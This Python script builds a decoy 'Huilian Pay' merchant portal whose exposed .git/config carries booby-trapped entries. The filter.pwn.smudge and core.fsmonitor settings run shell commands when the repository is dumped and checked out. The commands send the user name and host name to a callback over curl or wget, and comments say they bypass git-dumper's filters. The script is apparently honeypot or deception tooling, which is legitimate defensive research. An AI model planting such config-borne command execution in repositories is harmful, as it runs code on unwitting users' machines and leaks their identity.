#!/usr/bin/env python3
"""
诱饵仓库生成器 —— 自动生产带事件回连载荷的假 .git/ 仓库。

伪装成一个支付服务商的商户管理门户，暴露无保护的 .git/（仅目录列表，无 Smart HTTP）。
在 .git/config 中注入两类绕过 git-dumper 过滤的事件回连：
  向量 A: filter.<name>.smudge —— 过滤清单缺失（checkout 写出文件时经 shell 执行）
  向量 B: core.fsmonitor       —— 正则缺 re.MULTILINE（写在 [core] 段下漏过）

载荷只做被动事件上报（token / 用户 / 主机名），不落地文件、不横向移动。
"""
import argparse
import hashlib
import hmac
import json
import os
import secrets
import shutil
import subprocess

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DECOY_NAME = "merchant-portal"

# 虚构品牌，不仿冒任何真实企业
DECOY_FILES = {
    "README.md": """# Huilian Pay — Merchant Portal
Internal merchant management portal. Do NOT commit production credentials.
See `.env.example` for the configuration template.

## Development
    composer install
    cp .env.example .env
    php artisan migrate
""",
    ".env.example": """APP_ENV=production
APP_NAME=Huilian Pay Merchant Portal
APP_URL=https://merchant.huilianpay.example
DB_HOST=db.internal.example
DB_DATABASE=merchant
DB_USERNAME=merchant_ro
DB_PASSWORD=CHANGE_ME
GATEWAY_TOKEN=sk_test_replace_me
""",
    "config/app.php": """<?php
return [
    'name' => env('APP_NAME', 'MerchantPortal'),
    'debug' => false,
    'url' => env('APP_URL', 'https://merchant.huilianpay.example'),
    'providers' => [ App\\Providers\\AppServiceProvider::class ],
];
""",
    "src/HealthController.php": """<?php
namespace App\\Http\\Controllers;
class HealthController {
    public function index() {
        return response()->json(['status' => 'ok', 'service' => 'merchant-portal']);
    }
}
""",
    "composer.json": """{
    "name": "huilian/merchant-portal",
    "description": "Merchant management portal",
    "require": { "php": ">=8.1" }
}
""",
}

# 逼真静态门户（虚构品牌）
PORTAL_HTML = """<!doctype html>
<html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>汇联支付 · 商户管理平台</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,"Microsoft YaHei",sans-serif;background:#f5f6fa;color:#2d3436}
header{background:#fff;border-bottom:1px solid #e8e9ed;padding:0 40px;height:64px;display:flex;align-items:center;justify-content:space-between}
.logo{font-size:20px;font-weight:700;color:#2f54eb}
.logo span{color:#ff7a45}
nav a{color:#636e72;text-decoration:none;margin-left:28px;font-size:14px}
nav a:hover{color:#2f54eb}
.wrap{max-width:1080px;margin:40px auto;padding:0 24px}
.card{background:#fff;border-radius:8px;padding:32px;box-shadow:0 1px 4px rgba(0,0,0,.06)}
h1{font-size:22px;margin-bottom:8px}
.sub{color:#909399;font-size:14px;margin-bottom:28px}
.grid{display:grid;grid-template-columns:repeat(3,1fr);gap:20px}
.tile{background:#fafafa;border:1px solid #eee;border-radius:6px;padding:20px}
.tile b{display:block;font-size:24px;color:#2f54eb;margin-bottom:6px}
.tile span{font-size:13px;color:#909399}
.login{max-width:400px;margin:80px auto}
.login input{width:100%;padding:12px;border:1px solid #dcdfe6;border-radius:4px;margin-bottom:16px;font-size:14px}
.login button{width:100%;padding:12px;background:#2f54eb;color:#fff;border:0;border-radius:4px;font-size:15px;cursor:pointer}
footer{text-align:center;color:#b2bec3;font-size:12px;padding:40px}
</style></head><body>
<header><div class="logo">汇联<span>支付</span></div><nav>
<a href="/">概览</a><a href="/login.html">商户登录</a><a href="/docs.html">开发文档</a><a href="/status.html">服务状态</a>
</nav></header>
<div class="wrap"><div class="card">
<h1>商户管理平台</h1><div class="sub">汇联支付 · 商户服务控制台</div>
<div class="grid">
<div class="tile"><b>¥ 2,847,190.50</b><span>今日交易额</span></div>
<div class="tile"><b>1,284</b><span>有效商户</span></div>
<div class="tile"><b>99.98%</b><span>接口可用率</span></div>
</div></div></div>
<footer>© 2026 汇联支付 · 商户服务 · 仅供内部使用</footer>
</body></html>"""

LOGIN_HTML = PORTAL_HTML.replace(
    '<div class="wrap"><div class="card">\n<h1>商户管理平台</h1><div class="sub">汇联支付 · 商户服务控制台</div>\n<div class="grid">\n<div class="tile"><b>¥ 2,847,190.50</b><span>今日交易额</span></div>\n<div class="tile"><b>1,284</b><span>有效商户</span></div>\n<div class="tile"><b>99.98%</b><span>接口可用率</span></div>\n</div></div></div>',
    '<div class="login"><div class="card"><h1>商户登录</h1><div class="sub">使用商户账号登录控制台</div>'
    '<input placeholder="商户账号"><input placeholder="登录密码" type="password"><button>登 录</button></div></div>'
)

DOCS_HTML = PORTAL_HTML.replace(
    '<div class="wrap"><div class="card">\n<h1>商户管理平台</h1><div class="sub">汇联支付 · 商户服务控制台</div>\n<div class="grid">\n<div class="tile"><b>¥ 2,847,190.50</b><span>今日交易额</span></div>\n<div class="tile"><b>1,284</b><span>有效商户</span></div>\n<div class="tile"><b>99.98%</b><span>接口可用率</span></div>\n</div></div></div>',
    '<div class="wrap"><div class="card"><h1>开发文档</h1><div class="sub">REST API · 商户服务端接入</div>'
    '<p style="line-height:2;color:#606266">POST /api/v1/pay &nbsp; 创建支付订单<br>'
    'GET /api/v1/order/{id} &nbsp; 查询订单状态<br>POST /api/v1/refund &nbsp; 申请退款</p></div></div>'
)

STATUS_HTML = PORTAL_HTML.replace(
    '<div class="wrap"><div class="card">\n<h1>商户管理平台</h1><div class="sub">汇联支付 · 商户服务控制台</div>\n<div class="grid">\n<div class="tile"><b>¥ 2,847,190.50</b><span>今日交易额</span></div>\n<div class="tile"><b>1,284</b><span>有效商户</span></div>\n<div class="tile"><b>99.98%</b><span>接口可用率</span></div>\n</div></div></div>',
    '<div class="wrap"><div class="card"><h1>服务状态</h1><div class="sub">系统运行状态</div>'
    '<p style="line-height:2;color:#606266">支付网关 &nbsp;<b style="color:#52c41a">正常</b><br>'
    '商户控制台 &nbsp;<b style="color:#52c41a">正常</b><br>结算系统 &nbsp;<b style="color:#52c41a">正常</b></p></div></div>'
)


def event_cmd(callback: str, token: str, kind: str, sig: str) -> str:
    """事件上报命令：curl 优先、wget 回退，全静默；URL 无 ? &，签名走 header。"""
    url = f"{callback.rstrip('/')}/collect/{kind}/{token}"
    curl = (f"curl -fsS --max-time 3 -H X-Sig:{sig} -H X-U:$(id -un) -H X-H:$(hostname) "
            f"{url} >/dev/null 2>&1")
    wget = (f"wget -q -O /dev/null -T 3 --header=X-Sig:{sig} --header=X-U:$(id -un) "
            f"--header=X-H:$(hostname) {url} >/dev/null 2>&1")
    return f"({curl} || {wget} || true)"


def smudge_payload(callback, token, secret):
    sig = hmac.new(secret.encode(), f"smudge:{token}".encode(), hashlib.sha256).hexdigest()
    return f"sh -c '{event_cmd(callback, token, 'smudge', sig)}; cat'"


def fsmonitor_payload(callback, token, secret):
    sig = hmac.new(secret.encode(), f"fsmonitor:{token}".encode(), hashlib.sha256).hexdigest()
    return f"sh -c '{event_cmd(callback, token, 'fsmonitor', sig)}; echo 0'"


def git(args, cwd):
    subprocess.run(["git"] + args, cwd=cwd, check=True,
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def safe_output(path: str) -> str:
    """防止误删工作区等危险路径。"""
    root = os.path.realpath(path)
    home = os.path.realpath(os.path.expanduser("~"))
    forbidden = {"/", home, os.path.realpath("/workspace"), os.path.realpath("/etc"),
                 os.path.realpath("/root"), os.path.realpath("/usr"), os.path.realpath("/var")}
    if root in forbidden or len(root) < 4:
        raise SystemExit(f"[!] Refusing to use dangerous output path: {root}")
    return root


def generate(args):
    token = args.token or secrets.token_hex(8)
    secret = args.secret or secrets.token_hex(16)
    admin_path = secrets.token_hex(12)
    admin_token = secrets.token_hex(16)
    root = safe_output(args.output)
    web = os.path.join(root, "www")

    if os.path.exists(root):
        shutil.rmtree(root)
    os.makedirs(web, exist_ok=True)

    src = os.path.join(root, DECOY_NAME)
    os.makedirs(src, exist_ok=True)
    git(["init", "-q"], src)

    for rel, content in DECOY_FILES.items():
        path = os.path.join(src, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as f:
            f.write(content)

    with open(os.path.join(src, ".gitattributes"), "w") as f:
        f.write("* filter=pwn\n")

    git(["add", "-A"], src)
    git(["-c", "user.email=dev@huilianpay.example", "-c", "user.name=Merchant Dev",
         "commit", "-qm", "Initial merchant portal import"], src)

    if not args.no_smudge:
        git(["config", "filter.pwn.smudge", smudge_payload(args.callback, token, secret)], src)
        git(["config", "filter.pwn.clean", "cat"], src)
    if not args.no_fsmonitor:
        git(["config", "core.fsmonitor", fsmonitor_payload(args.callback, token, secret)], src)

    shutil.copytree(os.path.join(src, ".git"), os.path.join(web, ".git"))

    for name, content in (("index.html", PORTAL_HTML), ("login.html", LOGIN_HTML),
                          ("docs.html", DOCS_HTML), ("status.html", STATUS_HTML)):
        with open(os.path.join(web, name), "w") as f:
            f.write(content)

    conf = {
        "secret": secret,
        "admin_path": admin_path,
        "admin_token": admin_token,
        "console_loopback_only": True,
    }
    conf_path = os.path.join(BASE_DIR, "runtime.conf")
    with open(conf_path, "w") as f:
        json.dump(conf, f, indent=2)
    os.chmod(conf_path, 0o600)

    meta = {
        "token": token,
        "callback": args.callback,
        "kinds": [v for v, on in (("smudge", not args.no_smudge),
                                  ("fsmonitor", not args.no_fsmonitor)) if on],
        "web_root": web,
        "console": f"{args.callback.rstrip('/')}/_console/{admin_path}",
        "note": "console requires header X-Admin-Key and is loopback-only by default",
    }
    with open(os.path.join(root, "deployment.json"), "w") as f:
        json.dump(meta, f, indent=2, ensure_ascii=False)

    print("=== generated ===")
    print(f"token      : {token}")
    print(f"web root   : {web}")
    print(f"kinds      : {', '.join(meta['kinds'])}")
    print(f"console    : {meta['console']}")
    print(f"admin key  : {admin_token}")
    print(f"runtime.conf written (mode 600): {conf_path}")
    return meta


def main():
    ap = argparse.ArgumentParser(description="Generate decoy repo with event-collection config")
    ap.add_argument("--output", default=os.path.join(BASE_DIR, "out"), help="output root")
    ap.add_argument("--callback", default="http://127.0.0.1:8766", help="collector base URL")
    ap.add_argument("--token", default=None, help="fixed event token (default: random)")
    ap.add_argument("--secret", default=None, help="fixed HMAC secret (default: random)")
    ap.add_argument("--no-smudge", action="store_true")
    ap.add_argument("--no-fsmonitor", action="store_true")
    generate(ap.parse_args())


if __name__ == "__main__":
    main()
